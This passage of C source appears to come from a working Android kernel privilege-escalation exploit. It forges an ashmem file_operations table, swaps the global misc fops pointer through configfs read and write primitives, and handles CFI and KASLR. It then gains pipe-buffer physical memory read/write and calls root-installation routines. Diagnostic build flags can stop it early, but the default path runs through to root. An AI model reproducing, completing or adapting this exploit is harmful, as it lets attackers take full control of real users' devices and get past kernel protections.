    RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
static int try_fake_fops_flush_readback(const char *phase) {
  uint64_t observed = 0;
  uintptr_t target = fake_fops + FOPS_FLUSH_OFF;
  errno = 0;
  ssize_t n = configfs_read_once(-1, target, &observed, sizeof(observed));
  int read_errno = errno;
  int match = n == (ssize_t)sizeof(observed) && observed == 0;
  pr_info("cfi-%s flush readback ret=%zd errno=%d observed=%016llx "
          "expected=0000000000000000 match=%d\n",
          phase, n, read_errno, (unsigned long long)observed, match);
  rmg_diag_checkpoint_text("cfi-flush-readback",
                           (unsigned long long)(long long)n, observed,
                           phase);
  return match;
}
#endif

static int try_ashmem_fops_readback(void) {
  uint64_t observed_fops = 0;
  uintptr_t fops_slot = canon_addr(ASHMEM_MISC_FOPS);
  errno = 0;
  rmg_diag_checkpoint("fops-readback-start", fops_slot, fake_fops);
  ssize_t n = configfs_read_once(-1, fops_slot, &observed_fops,
                                 sizeof(observed_fops));
  int read_errno = errno;
  rmg_diag_checkpoint("fops-readback-result",
                      (unsigned long long)(long long)n, read_errno);
  rmg_diag_checkpoint("fops-readback-value", observed_fops, fake_fops);
  pr_info("ashmem fops readback ret=%zd errno=%d observed=%016llx "
          "expected=%016zx\n",
          n, read_errno, (unsigned long long)observed_fops, fake_fops);
  if (n != (ssize_t)sizeof(observed_fops)) {
    cfi_last_step = 40;
    cfi_last_errno = read_errno;
    return 0;
  }
  if ((uintptr_t)observed_fops != fake_fops) {
    cfi_last_step = 41;
    cfi_last_errno = 0;
    return 0;
  }
  __atomic_store_n(&fops_backing_retention_required, 1, __ATOMIC_RELEASE);
  cfi_last_step = 0;
  cfi_last_errno = 0;
  return 1;
}
#endif

#if RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
static int try_cfi_prewrite_fops_readback(const char *phase,
                                          uint32_t *mismatch_mask_out) {
  uint32_t mismatch_mask = 0;
  int pointer_ok = try_ashmem_fops_readback();
  int slots_ok = pointer_ok ?
      try_fake_fops_slots_readback(&mismatch_mask,
                                   canon_addr(ASHMEM_MISC_FOPS)) : 0;
  int all_ok = pointer_ok && slots_ok;
  int saved_errno = errno;

  pr_info("cfi-%s prewrite fops readback pointer=%d slots=%d "
          "mismatch=%08x errno=%d\n",
          phase, pointer_ok, slots_ok, mismatch_mask, saved_errno);
  rmg_diag_checkpoint_text("cfi-prewrite-fops", all_ok, mismatch_mask,
                           phase);
  if (mismatch_mask_out)
    *mismatch_mask_out = mismatch_mask;
  errno = saved_errno;
  return all_ok;
}
#endif

int try_cfi_stage(void) {
  /* The caller reaches this stage only after a route may have redirected the
   * global fops pointer. The run_exploit dispatcher starts the keeper after
   * this route returns, before any top-level exit can release these mappings. */
  __atomic_store_n(&fops_backing_retention_required, 1, __ATOMIC_RELEASE);
#if defined(RMG_DIAG_CFI_POINTER_READBACK_ONLY) && \
    RMG_DIAG_CFI_POINTER_READBACK_ONLY
  int pointer_readback_ok = try_ashmem_fops_readback();
  int pointer_readback_step = cfi_last_step;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cfi-pointer-readback-only-stop",
                      pointer_readback_ok, pointer_readback_step);
#endif
  cfi_last_step = 42;
  cfi_last_errno = 0;
  pr_warning("CFI pointer readback diagnostic complete ok=%d step=%d; "
             "stopping before CFI write, pipe, and root stages\n",
             pointer_readback_ok, pointer_readback_step);
  return 0;
#elif defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
    RMG_DIAG_UCLAMP_TRIGGER_ONLY && \
    (!defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY) && \
    (!defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     !RMG_DIAG_CFI_PHYSRW_PROOF_ONLY)
  cfi_last_step = 42;
  cfi_last_errno = 0;
  pr_warning("uclamp-trigger-only guard: refusing CFI stage\n");
  return 0;
#elif defined(RMG_DIAG_FOPS_READBACK_ONLY) && \
    RMG_DIAG_FOPS_READBACK_ONLY && \
    (!defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY) && \
    (!defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     !RMG_DIAG_CFI_PHYSRW_PROOF_ONLY)
  /* Read only ashmem_misc.fops through the existing configfs read callback.
   * Do not attempt the CFI write, pipe physical-RW, or root stages. */
  return try_ashmem_fops_readback();
#else
#if defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY && \
    !(defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) && \
    !(defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
      RMG_DIAG_CFI_PHYSRW_PROOF_ONLY)
  cfi_last_step = 33;
  cfi_last_errno = 0;
  pr_warning("PI-probe-only guard: refusing CFI/root stages\n");
  return 0;
#endif
  cfi_attempts++;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cfi-stage-start", cfi_attempts, getpid());
#endif
  int fd = -1;
  int cfi_write_attempted = 0;
  int cfi_diagnostic_stop = 0;

#if RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
  /* Match Candidate C's order: verify the global pointer first, then its
   * slots, before opening the descriptor that will carry the CFI write. */
  uint32_t preopen_mismatch_mask = 0;
  int preopen_readback_ok =
      try_cfi_prewrite_fops_readback("preopen", &preopen_mismatch_mask);
  int preopen_errno = errno;
  if (!preopen_readback_ok) {
    cfi_last_step = 48;
    cfi_last_errno = preopen_errno;
    goto fail;
  }
#endif

  fd = open_ashmem_device();

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("cfi-stage-open-failed", cfi_last_step,
                        cfi_last_errno);
#endif
    return 0;
  }

#if RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
  /* Check whether creating the write descriptor changed the validated table. */
  uint32_t postopen_mismatch_mask = 0;
  int postopen_readback_ok =
      try_cfi_prewrite_fops_readback("postopen", &postopen_mismatch_mask);
  int postopen_errno = errno;
  if (!postopen_readback_ok) {
    cfi_last_step = 49;
    cfi_last_errno = postopen_errno;
    goto fail;
  }
#endif

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  cfi_write_attempted = 1;
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  int write_errno = errno;
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, write_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cfi-stage-write", (unsigned long long)n,
                      write_errno);
#endif
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = write_errno;
    goto fail;
  }
  cfi_dirty_seen = 1;

  if (!repair_fake_fops_llseek(fd)) {
    cfi_last_step = 2;
    cfi_last_errno = errno;
    goto fail;
  }
  cfi_read_slot_ret = sizeof(uint64_t);

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  int read_errno = errno;
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, read_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cfi-stage-read", (unsigned long long)r,
                      read_errno);
#endif
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = read_errno;
    goto fail;
  }

  if (!kaslr_done) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

#if RMG_DIAG_CFI_FOPS_READBACK_STOP
  /* This stop measures the fake table after the CFI write/read, before the
   * post-CFI pipe preparation starts its second controlled-mm scan. The
   * failure cleanup intentionally leaves the global fops pointer backed
   * until reboot when no pipe physical-RW route exists. */
  int flush_ok = try_fake_fops_flush_readback("postwrite");
  uint32_t mismatch_mask = 0;
  int slots_ok = flush_ok ?
      try_fake_fops_slots_readback(&mismatch_mask,
                                   text_addr(NOOP_LLSEEK_CFI)) : 0;
  rmg_diag_checkpoint("cfi-postwrite-slots", slots_ok, mismatch_mask);
  rmg_diag_checkpoint("cfi-postwrite-readback-stop",
                      flush_ok && slots_ok, mismatch_mask);
  cfi_last_step = flush_ok && slots_ok ? 46 : 47;
  cfi_last_errno = flush_ok && slots_ok ? 0 : errno;
  cfi_diagnostic_stop = 1;
  pr_warning("post-CFI fops readback complete flush=%d slots=%d "
             "mismatch=%08x; stopping before pipe preparation and root\n",
             flush_ok, slots_ok, mismatch_mask);
  goto fail;
#endif

#if defined(RMG_DIAG_PIPE_AFTER_CFI) && RMG_DIAG_PIPE_AFTER_CFI
  /* Run the pipe-page oracle only after the normal route has validated the
   * forged ashmem read callback. The main-route thread owns this preparation
   * point; stop here before physical read/write or root installation. */
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-after-cfi-start", cfi_read_ret, 0);
#endif
  atomic_store(&pipe_prepare_done, 0);
  atomic_store(&pipe_prepare_request, 1);
  int pipe_waited = 0;
  /* This preparation can itself need more than two minutes on this device;
   * allow up to ten minutes while the enclosing RMG run has a 15-minute cap. */
  for (; pipe_waited < 60000; pipe_waited++) {
    if (atomic_load(&pipe_prepare_done))
      break;
    usleep(10000);
  }
  if (pipe_waited == 60000) {
    cfi_last_step = 36;
    cfi_last_errno = ETIMEDOUT;
    pr_warning("route-timed pipe diagnostic timed out\n");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-after-cfi-timeout", pipe_waited, 0);
#endif
    goto fail;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cfi-stage-pipe-return", pipebuf_page_base,
                      pipe_waited);
#endif
#if RMG_DIAG_PIPE_READONLY_PROOF_AFTER_CORRELATION
  int pipe_readonly_ok = run_pipe_reclaim_readonly_proof(fd);
  int pipe_readonly_errno = errno;
  pr_warning("post-CFI pipe read-only proof complete ok=%d idx=%d; "
             "scratch target-data writes and root installation skipped\n",
             pipe_readonly_ok, pipebuf_pipe_idx);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-readonly-proof-done", pipe_readonly_ok,
                      pipebuf_pipe_idx);
#endif
  cfi_last_step = pipe_readonly_ok ? 46 : 47;
  cfi_last_errno = pipe_readonly_ok ? 0 : pipe_readonly_errno;
  goto fail;
#elif defined(RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY) && \
    RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY
  /* Verify the candidate pipe-buffer identity and its unique live-pipe marker,
   * then stop before scratch physical writes and root installation. */
  int reclaim_correlation_ok = run_pipe_reclaim_diagnostic(fd);
  int reclaim_correlation_errno = errno;
  pr_warning("post-CFI pipe correlation diagnostic complete ok=%d idx=%d; "
             "scratch physical read/write and root installation skipped\n",
             reclaim_correlation_ok, pipebuf_pipe_idx);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-reclaim-after-cfi-only-done",
                      reclaim_correlation_ok, pipebuf_pipe_idx);
#endif
  cfi_last_step = reclaim_correlation_ok ? 44 : 45;
  cfi_last_errno = reclaim_correlation_ok ? 0 : reclaim_correlation_errno;
  goto fail;
#elif RMG_DIAG_PIPE_PHYSRW_ONLY
  /* Return through fail cleanup before install_android_root() can run. */
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-physrw-only-start", pipebuf_page_base,
                      pipebuf_pipe_idx);
#endif
#if RMG_DIAG_PIPE_RECLAIM_TRACE
#if RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION
  int physrw_only_ok = run_pipe_reclaim_physrw_diagnostic(fd);
  pr_warning("pipe reclaim physrw diagnostic complete ok=%d idx=%d; "
             "root installation skipped\n",
             physrw_only_ok, pipebuf_pipe_idx);
#else
  int physrw_only_ok = run_pipe_reclaim_diagnostic(fd);
  pr_warning("pipe reclaim trace diagnostic complete found=%d idx=%d; "
             "physical read/write and root installation skipped\n",
             physrw_only_ok, pipebuf_pipe_idx);
#endif
#else
  int physrw_only_ok = install_pipe_physrw(fd);
  pr_warning("pipe physrw-only diagnostic complete ok=%d idx=%d; "
             "root installation skipped\n",
             physrw_only_ok, pipebuf_pipe_idx);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-physrw-only-done", physrw_only_ok,
                      pipebuf_pipe_idx);
#endif
  cfi_last_step = 38;
  cfi_last_errno = physrw_only_ok ? 0 : errno;
  goto fail;
#elif RMG_DIAG_PIPE_AFTER_CFI_CONTINUE
  /* Preserve the validated route-timed pipe preparation, then continue into
   * install_pipe_physrw(). That function must pass cache identity, unique
   * marker correlation, and scratch read/write proof before root installation
   * is reachable. */
  if (!pipebuf_page_base) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pipe-after-cfi-null-base", pipebuf_page_base,
                        pipebuf_pipe_idx);
#endif
    cfi_last_step = 39;
    cfi_last_errno = ENODATA;
    pr_warning("route-timed pipe preparation returned no candidate page; "
               "aborting before the root path\n");
    goto fail;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-after-cfi-continue", pipebuf_page_base,
                      pipebuf_pipe_idx);
#endif
  pr_info("route-timed pipe preparation complete base=%016zx; continuing "
          "through gated physrw and root path\n", pipebuf_page_base);
#else
  cfi_last_step = 37;
  cfi_last_errno = 0;
  pr_warning("route-timed pipe diagnostic complete base=%016zx; "
             "physical read/write and root stages skipped\n",
             pipebuf_page_base);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-after-cfi-done", pipebuf_page_base,
                      pipebuf_pipe_idx);
#endif
  goto fail;
#endif
#endif

  pr_info("cfi starting pipe physrw\n");

  int installed = 0;
  pipe_stage_attempts = 0;
  for (int attempt = 0; attempt < PIPE_MAX_ATTEMPTS; attempt++) {
    pipe_stage_attempts++;
    if (attempt != 0) {
      reset_pipe_attempt();
    }
    pr_info("pipe physrw attempt=%d/%d\n", attempt + 1,
            PIPE_MAX_ATTEMPTS);
    if (install_child_root(fd)) {
      installed = 1;
      break;
    }
    pr_warning("pipe physrw attempt=%d/%d failed\n", attempt + 1,
               PIPE_MAX_ATTEMPTS);
    if (physrw_restore_attempted && !physrw_restore_ok) {
      pr_error("pipe physrw scratch restoration failed; aborting retries "
               "before the root path\n");
      break;
    }
    if (pipe_cache_gate_ok && physrw_read_ok && physrw_write_ok &&
        physrw_read64_ok && physrw_write64_ok && physrw_restore_ok) {
      break;
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

#if !defined(APP_PHYS_P0_ORACLE) || !APP_PHYS_P0_ORACLE
  if (!restore_slide_boot_id_pipe(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }
#endif

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  uintptr_t misc_fops_canon = canon_addr(ASHMEM_MISC_FOPS);
  pr_info("cfi restoring misc_fops canonical target=%016zx value=%016llx\n",
          misc_fops_canon, (unsigned long long)original_fops);
  cfi_restore_ret = configfs_write_once(
      fd, misc_fops_canon, &original_fops, sizeof(original_fops));
  if (cfi_restore_ret != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }
  fops_after = original_fops;

  uint64_t null_owner = 0;
  ssize_t owner =
    configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  cfi_owner_ret = owner;
  SYSCHK(close(fd));
  if (owner == (ssize_t)sizeof(null_owner)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("cfi-stage-success", cfi_attempts, owner);
#endif
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cfi-stage-owner-failed", cfi_last_step,
                      cfi_last_errno);
#endif
  return 0;

fail:
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  if (cfi_diagnostic_stop)
    rmg_diag_checkpoint("cfi-stage-diagnostic-stop", cfi_last_step,
                        cfi_last_errno);
  else
    rmg_diag_checkpoint("cfi-stage-fail", cfi_last_step, cfi_last_errno);
#endif
  if (cfi_write_attempted) {
    uint64_t original_fops_fail = data_addr(ASHMEM_FOPS);
    if (kaslr_done) {
      original_fops_fail = canon_addr(ASHMEM_FOPS);
    }
    if (pipebuf_page_base && pipebuf_pipe_idx >= 0) {
      uintptr_t misc_fops_canon = canon_addr(ASHMEM_MISC_FOPS);
      cfi_restore_ret = configfs_write_once(
          fd, misc_fops_canon, &original_fops_fail,
          sizeof(original_fops_fail));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      int restore_errno = errno;
      rmg_diag_checkpoint("cfi-global-restore-attempt",
                          (unsigned long long)(long long)cfi_restore_ret,
                          restore_errno);
#endif
      if (cfi_restore_ret == (ssize_t)sizeof(original_fops_fail))
        fops_after = original_fops_fail;
    } else {
      /* HARDENED_USERCOPY rejects configfs writes into kernel .data and
       * panic_on_oops makes that fatal. Until pipe physrw exists, leave the
       * swapped global pointer in place. The caller keeps the backing page
       * alive until the required reboot. */
      cfi_restore_ret = -1;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("cfi-global-restore-skipped",
                          (unsigned long long)pipebuf_page_base,
                          (unsigned long long)(long long)pipebuf_pipe_idx);
#endif
    }
    uint64_t null_owner_fail = 0;
    cfi_owner_ret = configfs_write_once(
        fd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    int owner_errno = errno;
    rmg_diag_checkpoint("cfi-owner-cleanup-write",
                        (unsigned long long)(long long)cfi_owner_ret,
                        owner_errno);
#endif
  }
  if (fd >= 0 && close(fd) < 0)
    pr_warning("cfi failure cleanup close fd=%d errno=%d\n", fd, errno);
  return 0;
#endif
}
